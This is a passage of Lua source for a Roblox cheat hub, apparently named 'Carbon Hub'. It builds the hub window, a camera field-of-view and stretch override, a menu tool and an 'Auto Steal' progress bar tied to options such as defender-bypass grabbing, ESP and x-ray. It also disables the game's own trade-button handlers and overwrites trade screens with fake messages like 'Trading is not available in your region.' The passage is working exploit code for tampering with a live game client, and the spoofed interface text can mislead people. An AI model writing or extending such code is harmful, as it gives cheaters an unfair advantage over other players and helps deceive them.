        end
        local startedAt29 = os.clock()
        if state2.flashT and startedAt29 - state2.flashT < 0.5 then
          return
        end
        state2.flashT = startedAt29
        if not settings.quickHide then
          state2.flashScan()
          state2.flashGhostFix()
          state2.scaleFix()
        end
      end, "elapsed")
      trackConnection2(connect19(heartbeat15, flashScan2))
    end

    --// === Hub Window, Tabs & Feature Bindings ===
    local function fn_420()
      local v_1212 = runService3
      local bindToRenderStep = v_1212.BindToRenderStep
      local v_1213 = Enum.RenderPriority.Camera.Value + 1
      local cameraFOV = profiler:Wrap("Camera FOV", function()
        local camera = world2.CurrentCamera
        if camera and settings.fOVEnabled then
          camera.FieldOfView = settings.fOV
          -- Apply Stretch by scaling the camera's up (Y) basis vector, which squashes the
          -- screen vertically (not the horizontal width). Produces a non-orthonormal CFrame
          -- (undone by state2.unstretch via Orthonormalize). Runs at RenderPriority.Camera + 1,
          -- after the camera script sets a fresh orthonormal CFrame, so it does not compound.
          local s = settings.stretchValue
          if s and s ~= 1 then
            local cf = camera.CFrame
            camera.CFrame = CFrame.fromMatrix(cf.Position, cf.XVector, cf.YVector * s, cf.ZVector)
            state2.stretchLast = true
          elseif state2.stretchLast then
            state2.unstretch()
          end
        elseif state2.stretchLast then
          state2.unstretch()
        end
      end, "elapsed")
      bindToRenderStep(v_1212, "CarbonHubFOV", v_1213, cameraFOV)
    end
    fn_420()
    profiler.Build.Mode = "Carbon"
    profiler.Build.Started = os.clock()
    local v_1214 = CarbonUI:CreateWindow({ Name = "Carbon Hub", Size = UDim2.new(0, 450, 0, 455) })
    v_1214:Watermark({ Name = "Carbon Hub", Version = CarbonTheme.Version })
    v_1214:Launcher({})
    local v_1215 = uiRoot
    actions.setQuickHide = function(p_624)
      settings.quickHide = p_624 and true or false
      if state2.quickHideToggle then
        state2.quickHideToggle:Set(settings.quickHide, false)
      end
      carbonGui.Enabled = not settings.quickHide
      if state2.hideChip then
        state2.hideChip.Visible = settings.quickHide
      end
      if state2.recoveryGui then
        state2.recoveryGui.Enabled = settings.quickHide
      end
      if actions._cf348 then
        actions._cf348(settings.quickHide)
      end
      actions._cf346(settings.quickHide)
      if actions._cf349 then
        actions._cf349(settings.hideAP)
      end
      if settings.quickHide then
        actions.clearVisualEffects()
      else
        if settings.baseESP and settings.baseXray then
          task.defer(function()
            actions.xraySetup(true)
          end)
        end
        if settings.baseESP and settings.allowedESP then
          task.defer(function()
            task.wait(0.1)
            actions.allowedESP_bdO()
          end)
        end
      end
    end
    actions.setGuiTransparency = function(p_625)
      settings.gUITransparency = math.clamp(tonumber(p_625) or 0, 0, 100)
      CarbonUI:SetSeeThrough(settings.gUITransparency)
    end
    actions.setGuiTransparency(settings.gUITransparency)
    actions.setGuiLocked = function(p_626)
      settings.lockGUI = p_626 and true or false
      state2.guiLocked = settings.lockGUI
      local function fn_421()
        CarbonUI:SetGuiLock(settings.lockGUI)
      end
      fn_421()
      if state2.lockGuiToggle then
        state2.lockGuiToggle:Set(settings.lockGUI, false)
      end
    end
    local function fn_422()
      CarbonUI:SetGuiLockHandler(actions.setGuiLocked)
    end
    fn_422()
    do
      local v_1216 = nil
      local num_109 = 0
      local function fn_424(p_627)
        if not p_627 then
          return
        end
        for _, el_233 in ipairs(p_627:GetChildren()) do
          if el_233 ~= v_1216 and el_233:IsA("Tool") and el_233.Name == "Carbon Hub Menu" then
            local function fn_423()
              el_233:Destroy()
            end
            fn_423()
          end
        end
      end
      local function fn_425()
        fn_424(localPlayer2:FindFirstChild("Backpack"))
        fn_424(localPlayer2.Character)
      end
      actions._cf352 = function()
        local v_1217 = v_1216
        v_1216 = nil
        if v_1217 then
          local function fn_426()
            v_1217:Destroy()
          end
          fn_426()
        end
        fn_425()
      end
      local function fn_430()
        if v_1216 and v_1216.Parent then
          return
        end
        local backpack13 = localPlayer2:FindFirstChild("Backpack")
        if not backpack13 then
          return
        end
        if v_1216 then
          local function fn_427()
            v_1216:Destroy()
          end
          fn_427()
          v_1216 = nil
        end
        fn_425()
        local tool5 = Instance.new("Tool")
        tool5.Name = "Carbon Hub Menu"
        tool5.RequiresHandle = false
        tool5.CanBeDropped = false
        tool5.ToolTip = "Hide / show Carbon Hub"
        if logoTexture then
          local function fn_428()
            tool5.TextureId = logoTexture
          end
          fn_428()
        end
        trackConnection2(tool5.Equipped:Connect(function()
          local startedAt30 = os.clock()
          if state2.hideEquipAt and startedAt30 - state2.hideEquipAt < 0.3 then
            return
          end
          state2.hideEquipAt = startedAt30
          actions.setQuickHide(not settings.quickHide)
          task.defer(function()
            local backpack14 = localPlayer2:FindFirstChild("Backpack")
            if backpack14 and tool5.Parent ~= backpack14 then
              local function fn_429()
                tool5.Parent = backpack14
              end
              fn_429()
            end
          end)
        end))
        tool5.Parent = backpack13
        v_1216 = tool5
      end
      local function fn_431()
        local startedAt31 = os.clock()
        if startedAt31 - num_109 < 0.1 then
          return
        end
        num_109 = startedAt31
        fn_430()
      end
      trackConnection2(localPlayer2.ChildAdded:Connect(function(p_628)
        if p_628.Name == "Backpack" then
          task.defer(fn_431)
        end
      end))
      trackConnection2(localPlayer2.CharacterAdded:Connect(function()
        task.defer(fn_431)
      end))
      local backpack15 = localPlayer2:FindFirstChild("Backpack")
      if backpack15 then
        trackConnection2(backpack15.ChildRemoved:Connect(function(p_629)
          if p_629 == v_1216 then
            task.defer(fn_431)
          end
        end))
      end
      task.spawn(function()
        fn_430()
        while running2 do
          task.wait(0.5)
          fn_431()
        end
      end)
    end
    state2.recoveryGui = nil
    state2.hideChip = nil
    do
      local pnl_47 = makeUI("Frame", {
        AnchorPoint = Vector2.new(0.5, 1),
        Position = UDim2.new(0.546, 0, 0.848, 0),
        Size = UDim2.new(0, 326, 0, 30),
        BorderSizePixel = 0,
        Visible = false,
        Parent = v_1215,
      })
      bindColor(pnl_47, "BackgroundColor3", "Base")
      roundCorners(pnl_47, 8)
      addBorder(pnl_47, 1.2)
      tbl_36["Steal Bar"] = pnl_47
      fn_101(pnl_47, tbl_35["Steal Bar"])
      CarbonUI:SetMinSize(pnl_47, 140, 28)
      makeDraggable(pnl_47, pnl_47)
      makeUI("TextLabel", {
        BackgroundTransparency = 1,
        Position = UDim2.new(0, 10, 0, 0),
        Size = UDim2.new(1, -20, 0, 18),
        Font = CarbonTheme.FontBold,
        Text = "",
        TextColor3 = CarbonTheme.Text,
        TextSize = 12,
        TextXAlignment = Enum.TextXAlignment.Left,
        Parent = pnl_47,
      })
      local pnl_48 = makeUI("Frame", {
        Position = UDim2.new(0, 10, 1, -11),
        Size = UDim2.new(1, -20, 0, 5),
        BorderSizePixel = 0,
        Parent = pnl_47,
      })
      CarbonUI:SolidSurface(pnl_48)
      bindColor(pnl_48, "BackgroundColor3", "Inset")
      roundCorners(pnl_48, 3)
      local pnl_49 = makeUI(
        "Frame",
        { Size = UDim2.fromScale(0, 1), BorderSizePixel = 0, ZIndex = 3, Parent = pnl_48 }
      )
      bindColor(pnl_49, "BackgroundColor3", "Accent")
      roundCorners(pnl_49, 3)
      registerGradient(
        makeUI("UIGradient", { Rotation = 0, Color = getGradientColors("edge"), Parent = pnl_49 }),
        "edge"
      )
      state2.stealMin = makeUI("TextLabel", {
        BackgroundTransparency = 1,
        AnchorPoint = Vector2.new(1, 1),
        Size = UDim2.new(0, 92, 0, 14),
        Position = UDim2.new(1, 0, 0, -3),
        Font = CarbonTheme.FontBold,
        Text = "0%",
        TextColor3 = CarbonTheme.Text,
        TextSize = 13,
        TextXAlignment = Enum.TextXAlignment.Right,
        ZIndex = 5,
        Parent = pnl_48,
      })
      local btn_16 = makeUI("TextButton", {
        AnchorPoint = Vector2.new(1, 1),
        Position = UDim2.new(1, -3, 1, -3),
        Size = UDim2.new(0, 16, 0, 14),
        BackgroundTransparency = 1,
        Text = "",
        ZIndex = 6,
        Parent = pnl_47,
      })
      local pnl_50 = makeUI("Frame", {
        AnchorPoint = Vector2.new(1, 1),
        Position = UDim2.new(1, 0, 1, 0),
        Size = UDim2.new(0, 10, 0, 2),
        BorderSizePixel = 0,
        ZIndex = 6,
        Parent = btn_16,
      })
      bindColor(pnl_50, "BackgroundColor3", "Accent")
      roundCorners(pnl_50, 1)
      local pnl_51 = makeUI("Frame", {
        AnchorPoint = Vector2.new(1, 1),
        Position = UDim2.new(1, 0, 1, 0),
        Size = UDim2.new(0, 2, 0, 10),
        BorderSizePixel = 0,
        ZIndex = 6,
        Parent = btn_16,
      })
      bindColor(pnl_51, "BackgroundColor3", "Accent")
      roundCorners(pnl_51, 1)
      local v_1218 = nil
      local position46 = nil
      local absoluteSize7 = nil
      trackConnection2(btn_16.InputBegan:Connect(function(input15)
        if v_1218 then
          return
        end
        if
          input15.UserInputType == Enum.UserInputType.MouseButton1
          or input15.UserInputType == Enum.UserInputType.Touch
        then
          v_1218 = input15
          position46 = input15.Position
          absoluteSize7 = pnl_47.AbsoluteSize
        end
      end))
      trackConnection2(userInputService3.InputEnded:Connect(function(p_630)
        if p_630 ~= v_1218 then
          return
        end
        v_1218 = nil
        if persistState then
          persistState()
        end
      end))
      trackConnection2(userInputService3.InputChanged:Connect(function(input16)
        if not v_1218 then
          return
        end
        if
          not (
            input16 == v_1218
            or v_1218.UserInputType == Enum.UserInputType.MouseButton1
              and input16.UserInputType == Enum.UserInputType.MouseMovement
          )
        then
          return
        end
        local scale5 = uiScale.Scale
        if scale5 <= 0 then
          scale5 = 1
        end
        local v_1219 = input16.Position - position46
        local v_1220 = math.max(1, getViewport().X / scale5 - 16)
        local v_1221 =
          math.clamp(absoluteSize7.X / scale5 + v_1219.X / scale5, math.min(140, v_1220), v_1220)
        local v_1222 = math.clamp(absoluteSize7.Y / scale5 + v_1219.Y / scale5, 28, 400)
        local floor9 = math.floor
        pnl_47.Size = UDim2.fromOffset(math.floor(v_1221), floor9(v_1222))
      end))
    end
    do
      local renderStepped4 = runService3.RenderStepped
      local connect20 = renderStepped4.Connect
      local cachedBar, cachedTitle, cachedFill = nil, nil, nil
      local stealProgressUI = profiler:Wrap("Steal progress UI", function()
        local bar = tbl_36["Steal Bar"]
        if not bar then
          return
        end
        if bar ~= cachedBar then
          cachedBar = bar
          cachedTitle = bar:FindFirstChildWhichIsA("TextLabel")
          local trk = state2.stealMin and state2.stealMin.Parent
          cachedFill = nil
          if trk then
            for _, child in ipairs(trk:GetChildren()) do
              if child:IsA("Frame") and child.ZIndex == 3 then
                cachedFill = child
                break
              end
            end
          end
        end
        local operation = state2.steal or {}
        local manual = state2.grabProgress
        local native = state2.nativeStealProgress
        if manual and (not settings.quickGrab or not manual.prompt.Parent) then
          state2.grabProgress = nil
          manual = nil
        end
        local active = operation.active == true
        local automatic = settings.autoStealBest
          or settings.autoStealNearest
          or settings.autoStealPriority
          or settings.defenderBypassGrab
          or settings.publicMethodGrab
        local visible = not flag_27
          and not settings.quickHide
          and (native ~= nil or manual ~= nil or active or automatic) == true
        if bar.Visible ~= visible then
          bar.Visible = visible
        end
        if not visible then
          return
        end
        local title = cachedTitle
        local progress = 0
        if native then
          progress = math.clamp((os.clock() - native.startedAt) / native.duration, 0, 1)
          if title then
            title.Text = operation.name or "Auto Steal"
          end
        elseif manual then
          progress = math.clamp((os.clock() - manual.startedAt) / manual.duration, 0, 1)
          if title then
            title.Text = manual.label
          end
        else
          if title then
            title.Text = active and (operation.name or "Auto Steal")
              or "Auto Steal                      Waiting for target"
          end
          progress = active and math.clamp((tick() - (operation.startedAt or tick())) / 2.6, 0, 1) or 0
        end
        if cachedFill then
          cachedFill.Size = UDim2.fromScale(progress, 1)
        end
        if state2.stealMin then
          if native then
            local remaining = native.waitUntil > 0 and native.waitUntil - os.clock()
              or native.duration - (os.clock() - native.startedAt)
            state2.stealMin.Text = string.format("%.1fs", math.max(0, remaining))
          else
            if manual then
              state2.stealMin.Text =
                string.format("%.1fs", math.max(0, manual.duration - (os.clock() - manual.startedAt)))
            elseif active then
              state2.stealMin.Text =
                string.format("%.1fs", math.max(0, 2.6 - (tick() - (operation.startedAt or tick()))))
            else
              state2.stealMin.Text = ""
            end
          end
        end
      end, "elapsed")
      trackConnection2(connect20(renderStepped4, stealProgressUI))
    end
    do
      local btn_17 = makeUI("TextButton", {
        AnchorPoint = Vector2.new(0.5, 1),
        Position = UDim2.new(0.5, 0, 0.9, 0),
        Size = UDim2.new(0, 150, 0, 36),
        BorderSizePixel = 0,
        AutoButtonColor = false,
        Font = CarbonTheme.FontBold,
        Text = "Allow / Disallow",
        TextColor3 = CarbonTheme.Text,
        TextSize = 13,
        Parent = v_1215,
      })
      bindColor(btn_17, "BackgroundColor3", "Base")
      roundCorners(btn_17, 8)
      addBorder(btn_17, 1.2)
      tbl_36["Allow Button"] = btn_17
      fn_101(btn_17, tbl_35["Allow Button"])
      makeDraggable(btn_17, btn_17)
      if userInputService3.TouchEnabled then
        btn_17.Size = UDim2.fromOffset(150, 44)
        btn_17.ZIndex = 2
        local onR7getpropertychangedsignalabsolutesizeconnect2 = function()
          local v_1223 = math.max(uiScale.Scale, 0.01)
          local v_1224 = getViewport() / v_1223
          local v_1225 = (btn_17.AbsolutePosition - uiRoot.AbsolutePosition) / v_1223
          local v_1226 = math.clamp(v_1225.X, 8, math.max(8, v_1224.X - 158))
          local v_1227 = math.clamp(v_1225.Y, 8, math.max(8, v_1224.Y - 52))
          if v_1226 ~= v_1225.X or v_1227 ~= v_1225.Y then
            local position47 = btn_17.Position
            btn_17.Position = UDim2.new(
              position47.X.Scale,
              position47.X.Offset + v_1226 - v_1225.X,
              position47.Y.Scale,
              position47.Y.Offset + v_1227 - v_1225.Y
            )
          end
        end
        trackConnection2(
          uiRoot
            :GetPropertyChangedSignal("AbsoluteSize")
            :Connect(onR7getpropertychangedsignalabsolutesizeconnect2)
        )
        trackConnection2(
          btn_17
            :GetPropertyChangedSignal("AbsolutePosition")
            :Connect(onR7getpropertychangedsignalabsolutesizeconnect2)
        )
        onR7getpropertychangedsignalabsolutesizeconnect2()
      end
      local binding5 = {
        key = nil,
        fn = function()
          actions._cf208()
        end,
        name = "Allow / Disallow",
      }
      local str_51 = "table"
      local v_1228 = type(tbl_35.pillKeys) == str_51 and tbl_35.pillKeys["Allow / Disallow"] or nil
      if v_1228 then
        local function fn_432()
          return keyCodes[v_1228]
        end
        local v_1229 = fn_432()
        if v_1229 then
          binding5.key = v_1229
        end
      end
      tbl_37[#tbl_37 + 1] = binding5
      local getKey2 = function()
        return "Allow / Disallow" .. (binding5.key and "  [" .. binding5.key.Name:sub(1, 4) .. "]" or "")
      end
      btn_17.Text = getKey2()
      trackConnection2(btn_17.MouseEnter:Connect(function()
        animate(btn_17, 0.1, { BackgroundColor3 = CarbonTheme.Hover })
      end))
      trackConnection2(btn_17.MouseLeave:Connect(function()
        animate(btn_17, 0.12, { BackgroundColor3 = CarbonTheme.Raised })
      end))
      trackConnection2(btn_17.MouseButton1Click:Connect(function()
        if not btn_17:GetAttribute("CarbonHubDragged") then
          actions._cf208()
        end
      end))
      local flag_93 = false
      local v_1230 = nil
      trackConnection2(btn_17.MouseButton2Click:Connect(function()
        if flag_93 then
          v_1230()
          return
        end
        flag_93 = true
        flag_19 = true
        btn_17.Text = "Allow / Disallow  [...]"
        v_1230 = listenForKey(function(p_631, p_632)
          flag_93 = false
          v_1230 = nil
          if not p_632 then
            binding5.key = p_631
            if persistState then
              persistState()
            end
          end
          btn_17.Text = getKey2()
          task.defer(function()
            flag_19 = false
          end)
        end)
      end))
    end
    local function fn_466()
      local connection7 = nil
      local tbl_175 = {}
      local function fn_433()
        local playerGui6 = localPlayer2:FindFirstChild("PlayerGui")
        playerGui6 = playerGui6 and playerGui6:FindFirstChild("LeftCenter")
        playerGui6 = playerGui6 and playerGui6:FindFirstChild("LeftCenter")
        local v_1231 = playerGui6 and playerGui6:FindFirstChild("Buttons")
        return v_1231 and v_1231:FindFirstChild("TradePlayerList")
      end
      actions._cf353 = function(p_633)
        local v_1232 = fn_433()
        if p_633 then
          if connection7 or not v_1232 then
            return
          end
          if v_330 then
            local function fn_435(p_634)
              local v_1233 = v_330(p_634)
              for _, el_234 in ipairs(v_1233) do
                if el_234.Enabled then
                  local function fn_434()
                    el_234:Disable()
                  end
                  fn_434()
                  tbl_175[#tbl_175 + 1] = el_234
                end
              end
            end
            fn_435(v_1232.Activated)
            fn_435(v_1232.MouseButton1Click)
          end
          connection7 = v_1232.Activated:Connect(function()
            local function fn_436()
              do
                require(replicatedStorage3.Controllers.NotificationController):Error(settings.fakeTradeMsg)
                return
              end
            end
            fn_436()
          end)
        else
          if connection7 then
            local function fn_437()
              connection7:Disconnect()
            end
            fn_437()
            connection7 = nil
          end
          for _, el_235 in ipairs(tbl_175) do
            local function fn_438()
              el_235:Enable()
            end
            fn_438()
          end
          tbl_175 = {}
        end
      end
      local rec_68 = nil
      local v_1234 = nil
      local rec_69 = nil
      local function fn_439()
        local tradePlazaPortal = world2:FindFirstChild("TradePlazaPortal")
        tradePlazaPortal = tradePlazaPortal and tradePlazaPortal:FindFirstChild("Portal")
        tradePlazaPortal = tradePlazaPortal and tradePlazaPortal:FindFirstChild("Prompt")
        tradePlazaPortal = tradePlazaPortal and tradePlazaPortal:FindFirstChild("ProximityPrompt")
        return tradePlazaPortal and tradePlazaPortal:IsA("ProximityPrompt") and tradePlazaPortal or nil
      end
      local tbl_176 = {}
      local tbl_177 = {}
      local tbl_178 = {}
      actions._cf354 = function(p_635)
        local function fn_440()
          if not p_635 then
            if v_1234 then
              v_1234:Disconnect()
              v_1234 = nil
            end
            if rec_69 then
              if rec_69.prompt.Parent then
                rec_69.prompt.Enabled = rec_69.enabled
              end
              rec_69 = nil
            end
            return
          end
          local v_1235 = fn_439()
          if not v_1235 then
            return
          end
          if rec_69 and rec_69.prompt ~= v_1235 then
            if v_1234 then
              v_1234:Disconnect()
              v_1234 = nil
            end
            if rec_69.prompt.Parent then
              rec_69.prompt.Enabled = rec_69.enabled
            end
            rec_69 = nil
          end
          if not rec_69 then
            rec_69 = { prompt = v_1235, enabled = v_1235.Enabled }
          end
          v_1235.Enabled = false
          if not v_1234 then
            v_1234 = trackConnection2(v_1235:GetPropertyChangedSignal("Enabled"):Connect(function()
              if settings.tradingPlazaBlock and v_1235.Enabled then
                v_1235.Enabled = false
              end
            end))
          end
        end
        fn_440()
        local billboardGui4 = workspace.TradePlazaPortal.Portal.Portal.Attachment.BillboardGui
        local shop = billboardGui4.Shop
        if p_635 then
          if not rec_68 then
            rec_68 = {
              Text = shop.Text,
              TextColor3 = shop.TextColor3,
              TextScaled = shop.TextScaled,
              Size = billboardGui4.Size,
            }
          end
          shop.TextColor3 = Color3.fromRGB(170, 0, 0)
          shop.Text = settings.fakeTradeMsg2
          shop.TextScaled = true
          if not shop:FindFirstChild(sessionTag .. "Con") then
            local uITextSizeConstraint = Instance.new("UITextSizeConstraint")
            uITextSizeConstraint.Name = sessionTag .. "Con"
            uITextSizeConstraint.MaxTextSize = 5
            uITextSizeConstraint.MinTextSize = 5
            uITextSizeConstraint.Parent = shop
          end
          billboardGui4.Size = UDim2.new(0, 300, 0, 50)
        else
          if rec_68 then
            shop.Text = rec_68.Text
            shop.TextColor3 = rec_68.TextColor3
            shop.TextScaled = rec_68.TextScaled
            billboardGui4.Size = rec_68.Size
            rec_68 = nil
          end
          local v_1236 = shop:FindFirstChild(sessionTag .. "Con")
          if v_1236 then
            v_1236:Destroy()
          end
        end
      end
      local function fn_441()
        local playerGui7 = localPlayer2:FindFirstChild("PlayerGui")
        return playerGui7 and playerGui7:FindFirstChild("TradePlayerList")
      end
      local function fn_442(p_636)
        if not (p_636 and p_636:IsA("Frame")) then
          return nil
        end
        return p_636:FindFirstChild("Fill")
      end
      local function fn_443(p_637)
        do
          local v_1237 = fn_442(p_637)
          local v_1238
          if v_1237 then
            v_1238 = v_1237:FindFirstChild("Send") or v_1237:FindFirstChild("Send", true)
          else
            v_1238 = v_1237
          end
          if not (v_1238 and (v_1238:IsA("ImageButton") or v_1238:IsA("TextButton"))) then
            return v_1237
          end
          local txt2 = v_1238:FindFirstChild("Txt", true)
          if not (txt2 and txt2:IsA("TextLabel")) then
            txt2 = nil
            for _, el_236 in ipairs(v_1238:GetDescendants()) do
              if el_236:IsA("TextLabel") then
                txt2 = el_236
                break
              else
                txt2 = nil
              end
            end
          end
          return v_1237, v_1238, txt2
        end
      end
      local function fn_444()
        local str_52 = tostring(settings.tradeListMsg or "")
        if str_52 == "" or str_52 == "LOCK Unavailable" then
          str_52 = "🔒 Unavailable"
        end
        return str_52
      end
      local function fn_445(p_638)
        local v_1239 = p_638 and p_638:FindFirstChild("Txt", true)
        if v_1239 and v_1239:IsA("TextLabel") then
          return v_1239
        end
        if p_638 then
          for _, el_237 in ipairs(p_638:GetDescendants()) do
            if el_237:IsA("TextLabel") then
              return el_237
            end
          end
        end
        return nil
      end
      local function fn_446(p_639)
        if not (p_639 and (p_639:IsA("ImageButton") or p_639:IsA("TextButton"))) then
          return false
        end
        if p_639:FindFirstAncestor("TradePrompts") then
          return p_639.Name == "Yes"
        end
        if p_639:FindFirstAncestor("TradeLiveTrade") then
          return p_639.Name == "ReadyButton"
        end
        return false
      end
      local function fn_447(p_640)
        local playerGui8 = localPlayer2:FindFirstChild("PlayerGui")
        if not playerGui8 then
          return false
        end
        for _, el_238 in ipairs({ "TradePrompts", "TradeLiveTrade" }) do
          local v_1240 = playerGui8:FindFirstChild(el_238)
          if v_1240 then
            for _, el_239 in ipairs(v_1240:GetDescendants()) do
              if fn_446(el_239) then
                p_640(el_239)
              end
            end
          end
        end
        return true
      end
      local function fn_450(p_641, p_642)
        p_642.conns = {}
        if not v_330 then
          return
        end
        for _, el_240 in ipairs({ "Activated", "MouseButton1Click" }) do
          local flag_94 = true
          local function fn_448()
            return v_330(p_641[el_240])
          end
          local v_1241 = fn_448()
          if flag_94 and v_1241 then
            for _, el_241 in ipairs(v_1241) do
              local function fn_449()
                el_241:Disable()
              end
              fn_449()
              p_642.conns[#p_642.conns + 1] = el_241
            end
          end
        end
      end
      local function fn_453(p_643)
        if not p_643 or tbl_177[p_643] then
          return
        end
        local v_1242 = fn_445(p_643)
        local rec_70 = {
          txt = v_1242,
          backgroundColor3 = p_643.BackgroundColor3,
          autoButtonColor = p_643.AutoButtonColor,
          active = p_643.Active,
          txtText = v_1242 and v_1242.Text,
          txtTextColor3 = v_1242 and v_1242.TextColor3,
          txtTextScaled = v_1242 and v_1242.TextScaled,
          txtTextSize = v_1242 and v_1242.TextSize,
          txtSize = v_1242 and v_1242.Size,
          txtPosition = v_1242 and v_1242.Position,
        }
        local function fn_451()
          rec_70.imageColor3 = p_643.ImageColor3
        end
        fn_451()
        tbl_177[p_643] = rec_70
        fn_450(p_643, rec_70)
        p_643.BackgroundColor3 = Color3.fromRGB(62, 62, 62)
        p_643.AutoButtonColor = false
        p_643.Active = false
        local function fn_452()
          p_643.ImageColor3 = Color3.fromRGB(90, 90, 90)
        end
        fn_452()
        if v_1242 then
          v_1242.Text = fn_444()
          v_1242.TextColor3 = Color3.fromRGB(235, 235, 235)
          v_1242.TextScaled = true
          v_1242.Size = UDim2.new(0.94, 0, 0.8, 0)
          v_1242.Position = UDim2.new(0.5, 0, 0.5, 0)
        end
      end
      local function fn_456(p_644)
        local v_1243 = tbl_177[p_644]
        if not v_1243 then
          return
        end
        p_644.BackgroundColor3 = v_1243.backgroundColor3
        p_644.AutoButtonColor = v_1243.autoButtonColor
        p_644.Active = v_1243.active
        if v_1243.imageColor3 then
          local function fn_454()
            p_644.ImageColor3 = v_1243.imageColor3
          end
          fn_454()
        end
        if v_1243.txt then
          v_1243.txt.Text = v_1243.txtText
          if v_1243.txtTextColor3 then
            v_1243.txt.TextColor3 = v_1243.txtTextColor3
          end
          if v_1243.txtTextScaled ~= nil then
            v_1243.txt.TextScaled = v_1243.txtTextScaled
          end
          if v_1243.txtTextSize then
            v_1243.txt.TextSize = v_1243.txtTextSize
          end
          if v_1243.txtSize then
            v_1243.txt.Size = v_1243.txtSize
          end
          if v_1243.txtPosition then
            v_1243.txt.Position = v_1243.txtPosition
          end
        end
        if v_1243.conns then
          for _, el_242 in ipairs(v_1243.conns) do
            local function fn_455()
              el_242:Enable()
            end
            fn_455()
          end
        end
        tbl_177[p_644] = nil
      end
      local function fn_457(p_645)
        local v_1244 = fn_441()
        if not v_1244 then
          return false
        end
        for _, el_243 in ipairs(v_1244:GetDescendants()) do
          if el_243:IsA("Frame") then
            local v_1245, v_1246 = fn_443(el_243)
            if v_1246 then
              p_645(el_243)
            end
          end
        end
        return true
      end
      local function fn_459()
        for _, el_244 in ipairs(tbl_178) do
          local function fn_458()
            el_244:Disconnect()
          end
          fn_458()
        end
        table.clear(tbl_178)
        actions._cf355 = nil
      end
      local function fn_462(p_646)
        if not p_646 then
          return
        end
        if tbl_176[p_646] then
          local v_1247 = tbl_176[p_646]
          if v_1247.txt then
            v_1247.txt.Text = fn_444()
          end
          local v_1248 = fn_442(p_646)
          local v_1249 = v_1248 and v_1248:FindFirstChild("RegionNote")
          if v_1249 then
            v_1249.AnchorPoint = Vector2.new(0.5, 0.5)
            v_1249.Position = UDim2.new(0.5, 0, 1.04, 6)
            v_1249.Size = UDim2.new(0.64, 0, 0.24, 0)
            v_1249.TextSize = 12
            v_1249.TextColor3 = Color3.fromRGB(175, 175, 185)
            v_1249.TextXAlignment = Enum.TextXAlignment.Center
            v_1249.Visible = true
          end
          return
        end
        local v_1250, v_1251, v_1252 = fn_443(p_646)
        if not v_1251 then
          return
        end
        tbl_176[p_646] = {
          send = v_1251,
          txt = v_1252,
          sendBackgroundColor3 = v_1251.BackgroundColor3,
          sendAutoButtonColor = v_1251.AutoButtonColor,
          sendActive = v_1251.Active,
          txtText = v_1252 and v_1252.Text,
          txtTextColor3 = v_1252 and v_1252.TextColor3,
          txtTextSize = v_1252 and v_1252.TextSize,
          txtTextScaled = v_1252 and v_1252.TextScaled,
          txtPosition = v_1252 and v_1252.Position,
          txtSize = v_1252 and v_1252.Size,
          txtFont = v_1252 and v_1252.Font,
        }
        local function fn_460()
          tbl_176[p_646].sendImageColor3 = v_1251.ImageColor3
        end
        fn_460()
        v_1251.BackgroundColor3 = Color3.fromRGB(62, 62, 62)
        v_1251.AutoButtonColor = false
        v_1251.Active = false
        local function fn_461()
          v_1251.ImageColor3 = Color3.fromRGB(90, 90, 90)
        end
        fn_461()
        if v_1252 then
          v_1252.Text = fn_444()
          v_1252.TextColor3 = Color3.fromRGB(235, 235, 235)
          v_1252.TextScaled = true
          v_1252.Size = UDim2.new(0.94, 0, 0.8, 0)
          v_1252.Position = UDim2.new(0.5, 0, 0.5, 0)
        end
        v_1250 = v_1250 or p_646
        local regionNote = v_1250:FindFirstChild("RegionNote")
        if not regionNote then
          regionNote = Instance.new("TextLabel")
          regionNote.Name = "RegionNote"
          tbl_176[p_646].createdRegionNote = true
        else
          tbl_176[p_646].regionNoteText = regionNote.Text
          tbl_176[p_646].regionNoteVisible = regionNote.Visible
          tbl_176[p_646].regionNoteParent = regionNote.Parent
        end
        regionNote.AnchorPoint = Vector2.new(0.5, 0.5)
        regionNote.Position = UDim2.new(0.5, 0, 1.04, 6)
        regionNote.Size = UDim2.new(0.64, 0, 0.24, 0)
        regionNote.ZIndex = (v_1250.ZIndex or 1) + 2
        regionNote.Visible = true
        regionNote.BackgroundTransparency = 1
        regionNote.BorderSizePixel = 0
        regionNote.Font = Enum.Font.Gotham
        regionNote.TextSize = 12
        regionNote.TextTruncate = Enum.TextTruncate.AtEnd
        regionNote.TextColor3 = Color3.fromRGB(175, 175, 185)
        regionNote.TextXAlignment = Enum.TextXAlignment.Center
        regionNote.Text = "Trading is not available in your region."
        regionNote.Parent = v_1250
      end
      local function fn_464(p_647)
        local v_1253 = tbl_176[p_647]
        if not v_1253 then
          return
        end
        local send2 = v_1253.send
        local txt3 = v_1253.txt
        if send2 then
          send2.BackgroundColor3 = v_1253.sendBackgroundColor3
          send2.AutoButtonColor = v_1253.sendAutoButtonColor
          send2.Active = v_1253.sendActive
          if v_1253.sendImageColor3 then
            local function fn_463()
              send2.ImageColor3 = v_1253.sendImageColor3
            end
            fn_463()
          end
        end
        if txt3 then
          txt3.Text = v_1253.txtText
          if v_1253.txtTextColor3 then
            txt3.TextColor3 = v_1253.txtTextColor3
          end
          if v_1253.txtTextSize then
            txt3.TextSize = v_1253.txtTextSize
          end
          if v_1253.txtTextScaled ~= nil then
            txt3.TextScaled = v_1253.txtTextScaled
          end
          if v_1253.txtPosition then
            txt3.Position = v_1253.txtPosition
          end
          if v_1253.txtSize then
            txt3.Size = v_1253.txtSize
          end
          if v_1253.txtFont then
            txt3.Font = v_1253.txtFont
          end
        end
        local v_1254 = fn_442(p_647)
        v_1254 = v_1254 and v_1254:FindFirstChild("RegionNote")
        if v_1254 and v_1253.createdRegionNote then
          v_1254:Destroy()
        elseif v_1254 then
          v_1254.Text = v_1253.regionNoteText
          if v_1253.regionNoteVisible ~= nil then
            v_1254.Visible = v_1253.regionNoteVisible
          end
          if v_1253.regionNoteParent then
            v_1254.Parent = v_1253.regionNoteParent
          end
        end
        tbl_176[p_647] = nil
      end
      actions._cf356 = function(p_648)
        local v_1255 = p_648 and settings.tradeListBlock
        fn_459()
        if v_1255 then
          local function fn_465()
            if not settings.tradeListBlock then
              return
            end
            fn_457(fn_462)
            fn_447(fn_453)
          end
          fn_465()
          local playerGui9 = localPlayer2:FindFirstChild("PlayerGui")
          if playerGui9 then
            tbl_178[#tbl_178 + 1] = playerGui9.ChildAdded:Connect(function(p_649)
              if
                p_649.Name == "TradePlayerList"
                or p_649.Name == "TradePrompts"
                or p_649.Name == "TradeLiveTrade"
              then
                task.defer(function()
                  task.wait(0.1)
                  actions._cf356(true)
                end)
              end
